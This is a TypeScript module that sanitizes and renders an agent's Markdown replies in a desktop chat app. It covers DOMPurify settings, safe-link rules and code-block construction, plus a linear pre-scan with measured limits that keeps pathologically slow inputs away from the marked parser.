    enumerable: true,
    get: () => rules,
    set: (r: Rules) => {
      rules = r?.block && r.inline ? { ...r, block: atStartRules(r.block), inline: atStartRules(r.inline) } : r;
    },
  });
  Object.defineProperty(tokenizer, "lexer", {
    configurable: true,
    enumerable: true,
    get: () => lexer,
    set: (l: LexerLike) => {
      lexer = l;
      trackPasses(l);
    },
  });
}

/** a lexer of this module's marked (for the tests) */
export function markedLexer(): Lexer {
  return new Lexer({ ...marked.defaults });
}

function esc(s: string) {
  return s.replace(/[&<>"']/g, (c) =>
    c === "&" ? "&amp;" : c === "<" ? "&lt;" : c === ">" ? "&gt;" : c === '"' ? "&quot;" : "&#39;",
  );
}

/** marked's output before sanitizing, and the code blocks its placeholders
 *  stand for. Throws a RangeError past BLOCK_DEPTH, TABLE_CELLS, HTML_MAX,
 *  LIST_ITEMS, RULES or the time budget (the running one, else `budgetMs`
 *  from now). */
export function renderRaw(text: string, budgetMs = renderBudget(text.length)): { html: string; blocks: CodeBlock[] } {
  pending = [];
  linkHtml = rules = 0;
  raw = text.includes("<") ? new RawNesting(text) : null;
  rawOff = false;
  try {
    const html = withBudget(() => marked.parse(text, { async: false }) as string, budgetMs);
    if (html.length > HTML_MAX) throw new RangeError(`markdown: html past ${HTML_MAX} characters`);
    return { html, blocks: pending };
  } finally {
    pending = [];
  }
}

/** A text node's data split at the placeholders: text runs stay strings,
 *  a placeholder becomes its block index (one past `count` is dropped). */
export function splitPlaceholders(data: string, count: number): (string | number)[] {
  const out: (string | number)[] = [];
  let last = 0;
  for (const m of data.matchAll(PLACEHOLDER)) {
    if (m.index > last) out.push(data.slice(last, m.index));
    const i = Number(m[1]);
    if (i < count) out.push(i);
    last = m.index + m[0].length;
  }
  if (last < data.length) out.push(data.slice(last));
  return out;
}

/** The DOM calls buildCodeBlock uses — the sanitizer's inert document in
 *  the app, a stand-in in the DOM-free tests. Strings passed to `append`
 *  become text nodes, never markup. */
export interface ElLike {
  setAttribute(name: string, value: string): void;
  append(...nodes: (ElLike | string)[]): void;
}
export interface DocLike {
  createElement(tag: string): ElLike;
}

/** hljs picks its grammar from `language-<id>`; anything else stays plain */
const LANG_ID = /^[\w+#.-]{1,32}$/;

/** A fenced block with its header + controls (expand for long blocks, wrap,
 *  open in browser for html/svg, copy). Controls are span[role=button];
 *  Chat's delegated click/keydown handler drives them via data-expanded /
 *  data-wrap on .code-block (data-lines rebuilds the expand label). */
export function buildCodeBlock(doc: DocLike, { text, lang }: CodeBlock): ElLike {
  const el = (tag: string, attrs: Record<string, string>, ...kids: (ElLike | string)[]) => {
    const e = doc.createElement(tag);
    for (const [k, v] of Object.entries(attrs)) e.setAttribute(k, v);
    e.append(...kids);
    return e;
  };
  const control = (cls: string, label: string, attrs: Record<string, string> = {}) =>
    el("span", { class: cls, role: "button", tabindex: "0", ...attrs }, label);
  const lines = text.split("\n").length;
  const long = lines > LONG_LINES;
  // html/svg can be looked at in a real browser (preview_html)
  const previewable = /^(html?|svg|xhtml)$/i.test(lang);
  const gutter = Array.from({ length: lines }, (_, i) => i + 1).join("\n");
  const actions: ElLike[] = [];
  if (long) actions.push(control("code-expand", tt("code.showAll", { n: lines }), { "aria-expanded": "false" }));
  actions.push(control("code-wrap", tt("code.wrap"), { "aria-pressed": "false" }));
  // …and shown here, in a visual's sandboxed frame
  if (previewable) actions.push(control("code-show", tt("code.showHere")));
  if (previewable) actions.push(control("code-open", tt("code.openBrowser")));
  actions.push(control("code-copy", tt("chat.copy"), { "aria-label": tt("chat.copyCode") }));
  return el(
    "div",
    { class: "code-block", ...(long ? { "data-long": "" } : {}), "data-lines": String(lines) },
    el("div", { class: "code-head" }, el("span", { class: "code-lang" }, lang || "code"), el("span", { class: "code-actions" }, ...actions)),
    el(
      "div",
      { class: "code-body" },
      el("pre", { class: "code-gutter", "aria-hidden": "true" }, el("code", {}, gutter)),
      el("pre", { class: "code-main" }, el("code", LANG_ID.test(lang) ? { class: `language-${lang}` } : {}, text)),
    ),
  );
}

/** Only these link schemes survive; relative/file/javascript hrefs are dropped. */
// http(s) and mailto only, and never a host that is one of the app's own
// protocols as Windows serves them (`tauri.localhost`, `rvvisual.localhost`…:
// Tauri gives their documents the IPC key). A regex is
// what DOMPurify takes, so it is read loosely: such a name anywhere before the
// query drops the link (an encoded dot too); lib/link-guard.ts is the second
// layer, on the click.
export const SAFE_LINK = /^(?:https?:(?![^?#]*(?:tauri|asset|ipc|rvvisual)(?:\.|%2e)localhost)|mailto:)/i;

export const PURIFY_CFG = {
  // map/area: an <area href> is a link Chat's anchor handler doesn't catch
  FORBID_TAGS: ["img", "picture", "source", "video", "audio", "iframe", "object", "embed", "form", "input", "button", "textarea", "select", "style", "link", "meta", "base", "svg", "math", "map", "area", "dialog", "template", "slot", "canvas", "marquee"],
  // allow-list, not deny-list: DOMPurify's default list has class, id, role,
  // tabindex, popover, slot, … and new ones arrive with new releases
  ALLOWED_ATTR: AGENT_ATTRS,
  ALLOW_DATA_ATTR: false,
  ALLOW_ARIA_ATTR: false,
  ALLOWED_URI_REGEXP: SAFE_LINK,
  // DOMPurify checks every attribute not on its URI-safe list against
  // ALLOWED_URI_REGEXP — with SAFE_LINK that dropped align="center",
  // start="3", colspan="2"… These are inert, only href is a URL.
  ADD_URI_SAFE_ATTR: AGENT_ATTRS.filter((a) => a !== "href"),
};

// DOMPurify keeps a removed element's content by moving its children out one
// by one, each read by index from a live NodeList the move has just changed:
// WebKit walks the list again for every read, so the time grows with the
// square of the children. One unknown element or `<form>` left open before
// 13,000 paragraphs (they all become its children) took 1.5 s in WKWebView,
// a single raw tag. hoistContent moves them out first, in one pass, where
// DOMPurify would move them itself, so its own loop finds none: the same
// result, in linear time.
/** What DOMPurify never keeps the content of (its default FORBID_CONTENTS),
 *  removes whole when it holds an element (its literal and escapable text
 *  elements) or never sees children in (the void elements). A superset,
 *  checked against DOMPurify's source (src/markdown-guard.test.ts). */
export const DROPS_CONTENT = SET(
  "annotation-xml audio colgroup desc foreignobject head iframe math mi mn mo ms mtext noembed noframes noscript plaintext script selectedcontent style svg template thead title video xmp textarea area base basefont bgsound br col embed frame hr img input keygen link meta param source track wbr",
);
/** fewer children than this cost DOMPurify's own loop nothing: left to it */
export const HOIST_FROM = 32;
const FORBIDDEN = new Set(PURIFY_CFG.FORBID_TAGS);
const XHTML = "http://www.w3.org/1999/xhtml";
/** The parts of a DOM node hoistContent uses (a stand-in in the tests). */
export interface HoistNode {
  nodeType: number;
  namespaceURI: string | null;
  firstChild: HoistNode | null;
  firstElementChild?: unknown;
  nextSibling: HoistNode | null;
  parentNode: HoistNode | null;
  childNodes: { length: number };
  ownerDocument: { createDocumentFragment(): HoistNode } | null;
  appendChild(n: HoistNode): unknown;
  insertBefore(n: HoistNode, ref: HoistNode | null): unknown;
}
/** DOMPurify's `uponSanitizeElement` step for `node`: when DOMPurify is
 *  about to remove it and keep its content (not allowed, or forbidden; not
 *  a DROPS_CONTENT one; an HTML element with an element among its
 *  children, so no other check of DOMPurify's removes it whole), and it has
 *  HOIST_FROM children or more, they are moved right after it. True when
 *  they were. */
export function hoistContent(node: HoistNode, tagName: string, allowedTags: Record<string, boolean | undefined>): boolean {
  if (node.nodeType !== 1 || (allowedTags[tagName] && !FORBIDDEN.has(tagName)) || DROPS_CONTENT.has(tagName)) return false;
  if (node.namespaceURI !== XHTML || !node.firstElementChild || node.childNodes.length < HOIST_FROM) return false;
  const parent = node.parentNode;
  const frag = node.ownerDocument?.createDocumentFragment();
  if (!parent || !frag) return false;
  for (let c = node.firstChild; c; c = node.firstChild) frag.appendChild(c);
  parent.insertBefore(frag, node.nextSibling);
  return true;
}

let purify: ReturnType<typeof DOMPurify> | null = null;
function sanitizer() {
  // own instance — nothing configured here leaks into another DOMPurify user
  if (!purify) {
    purify = DOMPurify(window);
    purify.addHook("uponSanitizeElement", (node, data) => {
      // the render's deadline, at every 16th node it visits (see "Time"):
      // a throw drops the whole result (renderSafe shows the text plain)
      tick();
      hoistContent(node as unknown as HoistNode, data.tagName, data.allowedTags);
    });
  }
  return purify;
}

/** DOMPurify with the app's settings, as renderMarkdown runs it (for
 *  scripts/markdown-webview, which compares it with DOMPurify alone). */
export function purifyHtml(html: string): string {
  return sanitizer().sanitize(html, { ...PURIFY_CFG });
}

/** The parts of a DOM node unwrapLinks uses (a stand-in in the tests). */
export interface NodeUp {
  nodeName: string;
  parentNode: NodeUp | null;
  childNodes: ArrayLike<unknown>;
  replaceWith(...nodes: never[]): void;
}

/** An `<a>` around a code block is agent markup left open before the fence
 *  (`<a href=…>`, blank line, code): the block's Copy / Show here would sit
 *  inside the link, and a click on one followed it wherever the container had
 *  no handler of its own. marked never puts a block in a
 *  link, so such an anchor goes and what it held stays. */
export function unwrapLinks(node: NodeUp): void {
  for (let p = node.parentNode; p; ) {
    const up = p.parentNode;
    if (p.nodeName.toUpperCase() === "A") p.replaceWith(...(Array.from(p.childNodes) as never[]));
    p = up;
  }
}

/** The parts of a DOM element inlineDepth uses (a stand-in in the tests). */
export interface ElUp {
  nodeName: string;
  firstElementChild: ElUp | null;
  nextElementSibling: ElUp | null;
}

/** How many inline elements the deepest element in `root` sits in (itself
 *  included): every element but the BLOCK_TAGS ones counts. Linear. */
export function inlineDepth(root: { firstElementChild: ElUp | null }): number {
  let max = 0;
  const stack: [ElUp, number][] = [];
  for (let c = root.firstElementChild; c; c = c.nextElementSibling) stack.push([c, 0]);
  while (stack.length) {
    const [el, above] = stack.pop()!;
    tick();
    const depth = BLOCK_TAGS.has(el.nodeName.toUpperCase()) ? above : above + 1;
    if (depth > max) max = depth;
    for (let c = el.firstElementChild; c; c = c.nextElementSibling) stack.push([c, depth]);
  }
  return max;
}

/** Swap the placeholders left in sanitized text nodes for the code blocks. */
function fillCodeBlocks(root: DocumentFragment, blocks: CodeBlock[]) {
  if (!blocks.length) return;
  const doc = root.ownerDocument;
  const walker = doc.createTreeWalker(root, NodeFilter.SHOW_TEXT);
  const hits: Text[] = [];
  for (let n = walker.nextNode(); n; n = walker.nextNode()) {
    tick();
    if ((n as Text).data.includes(OPEN)) hits.push(n as Text);
  }
  // the render's deadline at every block built (one text node can hold all
  // of them: fences with nothing but line breaks between)
  const build = (p: string | number) => {
    if (typeof p === "string") return p;
    checkBudget();
    return buildCodeBlock(doc, blocks[p]) as unknown as Node;
  };
  for (const node of hits) {
    const parts = splitPlaceholders(node.data, blocks.length);
    if (parts.every((p) => typeof p === "string")) continue;
    unwrapLinks(node as unknown as NodeUp);
    node.replaceWith(...parts.map(build));
  }
}

// marked (15.x) has inputs that cost far more than their size, measured in
// Node: 2.5 KB of `>` overflows the stack (RangeError), 4 KB of `[a](`
// takes 27 s, 32 KB of `` `a `` 6 s, 60 KB of `_a` 3.9 s. A message like
// that froze the window, or blanked it through the root error boundary —
// and again every time the session was opened, since the message is saved.
// `markdownRisk` is a linear scan that sends such text to plain rendering;
// the limits sit far above what real answers contain. It is the fast
// pre-filter: BLOCK_DEPTH and the render's deadline (above) still stop what it
// misses, after up to a budget's worth of work. Some of its limits (nestWork,
// scanWork) admit more than that budget: those texts end at the deadline.
export const MD_LIMITS = {
  /** whole message, characters */
  chars: 100_000,
  /** containers one line opens: `>` and list markers at its start
   *  (`containerDepthOf`). 2.5 KB of `>` overflowed the stack. A git
   *  conflict marker is 7 `>`, a pytest `--pdb` banner 34. */
  containerDepth: 40,
  /** what the block pass does at depth, the whole message (`nestWork`):
   *  each level lexes what it holds again (`hr` reads the rest of the line
   *  at every one, a list item expands its tabs again), so a line costs
   *  NEST_W.line + its length (tabs as 4) per level it can sit at
   *  (`nestingOf`): nesting built across lines by indentation (`\t` × 4k
   *  + `- ` × 8 on line k: 1.2 s in JavaScriptCore, a RangeError in Node)
   *  and lazy lines under a deep one (`>` × 40 + 49,000 lazy lines:
   *  0.48 s) both count. ~3 ns a unit there: ~0.12 s, twice that when
   *  the guard's own block pass runs too (a fence in the message) */
  nestWork: 40_000_000,
  /** `](` without a `)` after it on its line, per paragraph */
  openLinks: 40,
  /** `*` / `_` / `~` per paragraph */
  emphasis: 3_000,
  /** backticks per paragraph */
  backticks: 2_000,
  /** `*` / `_` / `~` in the whole message: the per-paragraph cost adds up —
   *  3,000 `_a` in each paragraph of 100 KB took 0.6–3.4 s */
  emphasisTotal: 8_000,
  /** `](` in the whole message, closed or not (marked 18 is slow on
   *  `[a](` × 25,000 + `)`; a cap keeps an upgrade from reopening it) */
  linksTotal: 4_000,
  /** marked's scans inside one word (`runWork`), the whole message: `www.a`
   *  + 99,990 `!` took 8.8 s in Node and 10 s in JavaScriptCore, 99,990 `a`
   *  + `@` 9.6 s / 13.8 s; this budget is ~30 ms, 100 KB of prose uses <1 % */
  runWork: 20_000_000,
  /** what openers that never close read on to the end of their paragraph
   *  (`scanWork`, in ns of the slower engine by SCAN_NS), the whole message:
   *  ~0.2 s */
  scanWork: 200_000_000,
};

/** nestWork's weights (its unit ~3 ns in JavaScriptCore). `line`: what a
 *  line costs each level it sits at beyond its length (lazy lines under a
 *  list or a quote: ~0.35–0.5 µs a line and level). `list` / `quote`: each
 *  container a line opens reads its prefix again, a list marker's level at
 *  ~100 ns a character, a quote's at ~8 (`- ` × 40 lines: 0.23 s, `>` × 40
 *  lines: 30 ms) */
const NEST_W = { line: 150, list: 30, quote: 3 };

/** a thematic break from here to the end of the line (marked tries `hr`
 *  before `list`, so `- - -` is a rule, not three lists) */
const HR_REST = /(?:(?:-[ \t]*){3,}|(?:\*[ \t]*){3,})$/y;
const isDigit = (c: string | undefined) => c !== undefined && c >= "0" && c <= "9";

/** The containers the start of a line opens in marked, and the space
 *  around them. `markers`: each `>` and each list marker (`-` `+` `*`, or
 *  1–9 digits and `.` / `)`, then a space or tab), with spaces and tabs
 *  between them; counting stops once past `max`. `lists`: the list markers
 *  among them. `cols`: the columns of those spaces and tabs, a tab as 4
 *  (marked expands a tab to up to 4 spaces, again at each level). `end`:
 *  where that prefix ends. `tabs`: the tabs in the whole line. */
export function containerPrefix(
  line: string,
  max: number,
): { markers: number; lists: number; cols: number; end: number; tabs: number } {
  let markers = 0;
  let lists = 0;
  let cols = 0;
  let i = 0;
  for (; i < line.length && markers <= max; ) {
    const c = line[i];
    if (c === " " || c === "\t") {
      cols += c === " " ? 1 : 4;
      i++;
      continue;
    }
    if (c === ">") {
      markers++;
      i++;
      continue;
    }
    let j = i;
    if (c === "-" || c === "+" || c === "*") j = i + 1;
    else {
      while (j - i < 9 && isDigit(line[j])) j++;
      if (j === i || (line[j] !== "." && line[j] !== ")")) break;
      j++;
    }
    if (line[j] !== " " && line[j] !== "\t") break;
    if (c === "-" || c === "*") {
      HR_REST.lastIndex = i;
      if (HR_REST.test(line)) break;
    }
    markers++;
    lists++;
    i = j;
  }
  let tabs = 0;
  for (let t = line.indexOf("\t"); t >= 0; t = line.indexOf("\t", t + 1)) tabs++;
  return { markers, lists, cols, end: i, tabs };
}

/** How many containers the start of a line opens in marked (`containerPrefix`). */
export function containerDepthOf(line: string, max: number): number {
  return containerPrefix(line, max).markers;
}

/** How deep a line can sit in containers (quotes, list items), at most:
 *  those it opens, plus one per 2 columns of the space around them past the
 *  one each marker needs (a list item's content is indented at least 2
 *  columns; a quote needs its own `>`), or, for a line no blank line comes
 *  before, the depth of the line above (a lazy line continues the paragraph
 *  there, at its depth). */
export function nestingOf(markers: number, cols: number, above: number): number {
  return Math.max(markers + Math.floor(Math.max(0, cols - markers) / 2), above);
}

// marked 15's GFM inline rules scan to the end of the current word at every
// token start: the text rule looks ahead for `<email chars>+@` (so a long
// word becomes one token per `!` `*` `_` `~` `` ` `` and per `www.`, and one
// per character when an `@` ends it), and an autolink (`www.`, `http://`) drops one
// trailing `?!.,:;*_'"~)` per pass over the whole link; an unbalanced `(`
// cuts a link short, so every later `www.` / `http://` in the same word
// starts one more that reads on to the whitespace (`www.a(` × 16,500: 3 s
// in JavaScriptCore). None of this is counted by the limits above; each is
// quadratic in the word. What the link rule does after a `](` is counted
// per unit by `linkWork`.
/** the characters of marked's email lookahead (its GFM `text` rule) */
const EMAIL_CHARS = new Set("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789.!#$%&'*+/=?_`{|}~-");
/** where marked's `text` rule stops inside such a word (and before every
 *  `www.`, case-sensitive like the rule, link or not) */
const WORD_STOPS = new Set("!*_~`");
/** what an autolink's backpedal drops one at a time from its end */
const BACKPEDAL = new Set("?!.,:;*_'\"~)");
const LINK_START = /(?:https?:\/\/|ftp:\/\/|www\.)/gi;
/** an autolink runs to whitespace or `<` */
const LINK_REST = /[^\s<]*/y;

/** What marked's per-word scans cost on one line: a word's length times the
 *  tokens that start inside it, plus, for every autolink start (nested ones
 *  too), what is left of its word times one more than the trailing
 *  punctuation it gives back. Linear. */
function runWork(line: string): number {
  let work = 0;
  for (let i = 0; i < line.length; ) {
    if (!EMAIL_CHARS.has(line[i])) {
      i++;
      continue;
    }
    const from = i;
    let stops = 0;
    for (; i < line.length && EMAIL_CHARS.has(line[i]); i++) {
      if (WORD_STOPS.has(line[i]) || (line[i] === "w" && line.startsWith("www.", i))) stops++;
    }
    const len = i - from;
    work += len * (line[i] === "@" ? len : stops + 1);
  }
  LINK_START.lastIndex = 0;
  // the run (to whitespace or `<`) the last start was in, and its tail
  let end = -1;
  let tail = 0;
  for (let m = LINK_START.exec(line); m; m = LINK_START.exec(line)) {
    if (m.index >= end) {
      LINK_REST.lastIndex = m.index + m[0].length;
      LINK_REST.exec(line);
      end = LINK_REST.lastIndex;
      tail = 0;
      while (tail < end - m.index && BACKPEDAL.has(line[end - 1 - tail])) tail++;
    }
    work += (end - m.index) * (1 + Math.min(tail, end - m.index));
    // not `end`: a link cut short at a `(` leaves the starts after it to
    // be matched again, each reading on to the same whitespace
    LINK_START.lastIndex = m.index + m[0].length;
  }
  return work;
}

/** what marked's `\s*` takes: a JS `\s` character */
function isJsSpace(code: number): boolean {
  return (
    code === 0x20 ||
    (code >= 0x09 && code <= 0x0d) ||
    code === 0xa0 ||
    code === 0x1680 ||
    (code >= 0x2000 && code <= 0x200a) ||
    code === 0x2028 ||
    code === 0x2029 ||
    code === 0x202f ||
    code === 0x205f ||
    code === 0x3000 ||
    code === 0xfeff
  );
}

/** the longest run of `\s` right after a `](` that `linkWork` lets through */
export const LINK_SPACE_RUN = 32;
/** what linkWork's terms cost against runWork's unit (~1.5 ns), measured in
 *  JavaScriptCore: a title read on ~20 ns a character (`[a](` + 6,300 `(`:
 *  0.38 s; `![a](` + 6,200 `(`: 0.73 s), the `\s*` after an href that ends
 *  in a space run ~2 ns (`[a](b` + 99,000 NBSP: 9 s) */
const LINK_W = { title: 20, hrefSpace: 2 };

// marked 15's link rule after the `](`:
//   \s* (<…>|[^ \t\n\x00-\x1f]*) (?:[ \t]*(?:\n[ \t]*)? ("…"|'…'|(…)))? \s* \)
// When no `)` ends it, every split of a whitespace run between the leading
// `\s*`, the href (which takes no-break and other non-ASCII spaces), the
// `[ \t]*` and the trailing `\s*` is tried: cubic in the run (2,000 U+3000
// or NBSP: 2.6 s in JavaScriptCore; 99,000 spaces: 13 s in Node), and `\s*`
// crosses lines. Each `(` `"` `'` the href can end before opens a title that
// reads on to its closer, or to the end of the paragraph (`[a](` + 99,000
// `(`: 9.5 s in Node).
/** What the link rule reads after each `](` of one unit (a paragraph, cell,
 *  heading), in runWork's units: what is left of its href, the whitespace
 *  splits (a run's cube / 6 right after the `](`, square / 2 after the href,
 *  and from each place in the href the rest of the `\s` run there) and each
 *  title it can open × what that title reads (LINK_W), twice after an `![`.
 *  -1 when a run right after a `](` is longer than LINK_SPACE_RUN (no
 *  answer has that). Linear. */
export function linkWork(unit: string): number {
  if (!unit.includes("](")) return 0;
  const n = unit.length;
  // per position: where its `\s` run ends, where its href run ends, and
  // the sum of what titles opened before it read
  const spaceEnd = new Int32Array(n + 1);
  const hrefEnd = new Int32Array(n + 1);
  const titles = new Float64Array(n + 1);
  // and the sum of (spaceEnd − position) before it: what the trailing `\s*`
  // reads from each place the href can give back to
  const spaces = new Float64Array(n + 1);
  spaceEnd[n] = hrefEnd[n] = n;
  const title = new Float64Array(n);
  // the next `)` `"` `'` no backslash escapes, at or after i + 1
  let close = n;
  let dquote = n;
  let squote = n;
  for (let i = n - 1; i >= 0; i--) {
    const c = unit.charCodeAt(i);
    spaceEnd[i] = isJsSpace(c) ? spaceEnd[i + 1] : i;
    hrefEnd[i] = c > 0x20 ? hrefEnd[i + 1] : i;
    if (c === 0x28) title[i] = close - i;
    else if (c === 0x22) title[i] = dquote - i;
    else if (c === 0x27) title[i] = squote - i;
    if (i > 0 && unit.charCodeAt(i - 1) === 0x5c) continue;
    if (c === 0x29) close = i;
    else if (c === 0x22) dquote = i;
    else if (c === 0x27) squote = i;
  }
  for (let i = 0; i < n; i++) {
    titles[i + 1] = titles[i] + title[i];
    spaces[i + 1] = spaces[i] + (spaceEnd[i] - i);
  }
  const image = unit.indexOf("![");
  let work = 0;
  for (let i = unit.indexOf("]("); i >= 0; i = unit.indexOf("](", i + 1)) {
    const from = i + 2;
    const lead = spaceEnd[from];
    const w = lead - from;
    if (w > LINK_SPACE_RUN) return -1;
    const href = hrefEnd[lead];
    const after = spaceEnd[href];
    const t = after - href;
    let here = after - from + (w * w * w) / 6 + (t * t) / 2;
    // the href takes no-break and other non-ASCII spaces: it gives them back
    // one at a time and the trailing `\s*` reads the rest of the run from
    // each, once per split of the lead run
    here += LINK_W.hrefSpace * (spaces[href] - spaces[lead]) * (1 + w);
    // every title the href can end before, once per split of the lead run,
    // and one after the href and the spaces after it
    here += LINK_W.title * ((titles[href] - titles[lead]) * (1 + w) + (after < n ? title[after] : 0));
    // `![…](` is tried twice (at the `!` and at the `[`); any `![` before
    // counts, as which `[` a label starts at is marked's to say
    work += image >= 0 && image < i ? 2 * here : here;
  }
  return work;
}

/** A line no paragraph runs across: empty or spaces only. A line of tabs
 *  or no-break spaces does NOT end one in marked (`a *b\n\t\nc* d` is one
 *  paragraph, one `<em>`), so it starts no counter over. */
const BLANK = /^ *$/;
const isAlnum = (c: string | undefined) => c !== undefined && /[A-Za-z0-9]/.test(c);
const isSpace = (c: string | undefined) => c === undefined || /\s/.test(c);

// What an opener that never closes reads, in ns of the slower engine
// (JavaScriptCore, or Node on a two-byte string): marked's strikethrough
// rule, tried at a `~` or `~~` before a non-space that a later run could
// close (lastDelCloser: else the rule isn't run, see the `del` tokenizer),
// reads on to the end of its text at ~8 ns a character while
// that is under ~24,000 characters, and at ~90 ns past it (JavaScriptCore's
// regex JIT gives up on the lazy scan there and its interpreter runs it:
// 2,900 `~a ` before 88 KB of words took 24 s); emphasis, tried at each `*`
// / `_` that can open, reads on at ~2.5 ns a character and ~120 ns for each
// `*` / `_` it passes (2,900 `*a ` alone, 8.7 KB: 0.5 s in Node), ~1.6 times
// that once a character past U+00FF makes the message a two-byte string
// (0.8 s; its paragraphs are slices of it and stay two-byte); an html comment,
// `<?…?>`, `<!X…>` or CDATA that never ends reads on at ~1 ns a character
// (`a<!--` × 19,800: 0.7 s).
const SCAN_NS = { delChar: 10, delCharSlow: 100, emChar: 2.5, emDelim: 120, emWide: 1.6, tagChar: 1 };
/** what a strikethrough opener may have left to read and stay at delChar
 *  (measured: 24,000; the JIT's limit is a size, so a margin) */
const DEL_JIT_CHARS = 20_000;

/** The inline-syntax counters over units of text that marked will tokenize
 *  for inline syntax (a paragraph, a heading, a table cell). A unit's own
 *  counters start over at a blank line; the totals run through all of them. */
function inlineRisk(units: Iterable<string>, limits: typeof MD_LIMITS, wide: boolean): string | null {
  const em = wide ? SCAN_NS.emWide : 1;
  let emphasisAll = 0;
  let linksAll = 0;
  let runAll = 0;
  let scanAll = 0;
  for (const unit of units) {
    lineTick();
    // per unit, not per line: the link rule's `\s*` crosses lines
    const linked = linkWork(unit);
    if (linked < 0) return "links";
    runAll += linked;
    let links = 0;
    let emphasis = 0;
    let ticks = 0;
    let start = 0;
    // per paragraph (no span crosses a blank line): what its openers read
    // on to its end (SCAN_NS), the sum of what is left after each being
    // count × size − the sum of their offsets. Only a `*` / `_` whose run is
    // followed by a non-space opens (marked's left-delimiter rule), and a `_`
    // between two ASCII letters or digits never does: marked turns it down
    // when the character before is a letter or digit, and that character is
    // the end of a text token (a link, code span, tag or escape never ends in
    // one; an autolink would have taken the `_` too)
    let openers = 0;
    let size = 0;
    let openerAt = 0;
    // a strikethrough opener's cost depends on what it has left (SCAN_NS)
    // (where, how many tildes), and where the last run that could close one
    // of 1 / 2 tildes starts (lastDelCloser's rule): an opener with none after
    // it costs nothing (marked's rule isn't run: see the `del` tokenizer)
    let delAt: [number, number][] = [];
    let closers = [-1, -1];
    let passed = 0;
    let tags = 0;
    let tagAt = 0;
    const paragraphEnds = () => {
      for (const [at, n] of delAt) {
        if (closers[n - 1] <= at + n) continue;
        const left = size - at;
        scanAll += left * (left < DEL_JIT_CHARS ? SCAN_NS.delChar : SCAN_NS.delCharSlow);
      }
      closers = [-1, -1];
      scanAll +=
        em * (SCAN_NS.emChar * (openers * size - openerAt) + SCAN_NS.emDelim * passed) +
        SCAN_NS.tagChar * (tags * size - tagAt);
      openers = size = 0;
      openerAt = passed = tags = tagAt = 0;
      delAt = [];
    };
    while (start <= unit.length) {
      lineTick();
      let end = unit.indexOf("\n", start);
      if (end < 0) end = unit.length;
      const line = unit.slice(start, end);
      start = end + 1;
      if (BLANK.test(line)) {
        links = emphasis = ticks = 0;
        paragraphEnds();
        continue;
      }
      const offset = size;
      size += line.length + 1;
      let lastClose = -1;
      for (let i = line.length - 1; i >= 0; i--) {
        if (line[i] === ")") {
          lastClose = i;
          break;
        }
      }
      // where the `*` / `_` run the last one was in ends
      let runEnd = -1;
      for (let i = 0; i < line.length; i++) {
        const c = line[i];
        if (c === "*" || c === "_" || c === "~") {
          emphasis++;
          emphasisAll++;
          if (c === "~") {
            // a run of one or two from here, then a non-space: the rule's
            // opening (an escape before can make any `~` a token's start)
            let j = i;
            while (j < i + 3 && line[j] === "~") j++;
            if (j - i <= 2 && !isSpace(line[j])) delAt.push([offset + i, j - i]);
            if (line[i - 1] !== "~") {
              // a run starts here: could its last 1 / 2 tildes close one?
              let end = i + 1;
              while (line[end] === "~") end++;
              for (const n of [1, 2]) {
                const c = end - n;
                if (c < i) continue;
                const plain = c === i && i > 0 && !isSpace(line[i - 1]) && line[i - 1] !== "\\";
                if (plain || (c > 1 && line[c - 2] === "\\")) closers[n - 1] = offset + c;
              }
            }
          } else {
            // each opener before this one passes it
            passed += openers;
            // marked's opening delimiter: the run (from here: a token can
            // start inside one) is followed by a non-space
            if (i >= runEnd) {
              runEnd = i + 1;
              while (line[runEnd] === c) runEnd++;
            }
            if (!isSpace(line[runEnd]) && (c === "*" || !isAlnum(line[i - 1]) || !isAlnum(line[i + 1]))) {
              openers++;
              openerAt += offset + i;
            }
          }
        } else if (c === "`") ticks++;
        else if (c === "]" && line[i + 1] === "(") {
          linksAll++;
          if (lastClose < i) links++;
        } else if (c === "<" && (line[i + 1] === "!" || line[i + 1] === "?")) {
          tags++;
          tagAt += offset + i;
        }
      }
      if (emphasisAll > limits.emphasisTotal) return "emphasis";
      if (linksAll > limits.linksTotal) return "links";
      if (links > limits.openLinks) return "links";
      if (emphasis > limits.emphasis) return "emphasis";
      if (ticks > limits.backticks) return "backticks";
      runAll += runWork(line);
    }
    paragraphEnds();
  }
  // after the counters above, so text over one of those still says which
  if (runAll > limits.runWork) return "runs";
  if (scanAll > limits.scanWork) return "scan";
  return null;
}

/** a line that could open a fenced block, also inside a quote or a list item:
 *  the cheap test that decides whether the text needs marked's own block pass
 *  (below) at all */
const FENCE_LEAD = /^[ \t>]*(?:(?:[-*+]|\d{1,9}[.)])[ \t]+)*(?:`{3,}|~{3,})/m;

interface BlockTok {
  type: string;
  text?: string;
  tokens?: BlockTok[];
  items?: BlockTok[];
  header?: { text: string }[];
  rows?: { text: string }[][];
}

/** The texts marked 15 will run its INLINE tokenizer over, read from its own
 *  block pass: a fenced / indented code block, raw HTML and a link definition
 *  are left out, everything else counts. A hand-written model of fences
 *  disagreed with marked's grammar (a backtick fence line with a backtick in
 *  its info string is a paragraph; fence-looking lines inside an HTML block or
 *  a definition's title are not fences) and one disagreement hid the rest of
 *  the message from every counter. Block lexing is cheap (the cost is in the
 *  inline pass, which this never runs); a throw means a nesting marked can't
 *  take (a stack overflow, BLOCK_DEPTH) or a pass over the time budget, so
 *  the text is not rendered by it. */
function inlineUnits(text: string): string[] {
  const lexer = new Lexer({ ...marked.defaults });
  const root = withBudget(() => lexer.blockTokens(text, []), renderBudget(text.length)) as unknown as BlockTok[];
  const units: string[] = [];
  const stack: BlockTok[] = [...root].reverse();
  while (stack.length) {
    const t = stack.pop()!;
    switch (t.type) {
      case "code":
      case "html":
      case "def":
      case "hr":
      case "space":
        break;
      case "list":
        for (const item of (t.items ?? []).slice().reverse()) stack.push(item);
        break;
      case "table":
        for (const c of t.header ?? []) units.push(c.text);
        for (const row of t.rows ?? []) for (const c of row) units.push(c.text);
        break;
      default:
        if (t.tokens?.length && t.type !== "paragraph" && t.type !== "text" && t.type !== "heading") {
          // blockquote, list item: their content is block tokens again
          for (const c of [...t.tokens].reverse()) stack.push(c);
        } else if (typeof t.text === "string") {
          units.push(t.text);
        }
    }
  }
  return units;
}

/** Why `text` must not go through marked, or null when it may. Code blocks
 *  are not counted (marked doesn't parse inline syntax there); which lines
 *  those are is read from marked's own block pass, never guessed. */
export function markdownRisk(source: string, limits = MD_LIMITS): string | null {
  if (source.length > limits.chars) return "size";
  try {
    return riskOf(source, limits);
  } catch (e) {
    // the render's deadline, reached in the scans below (see "Time")
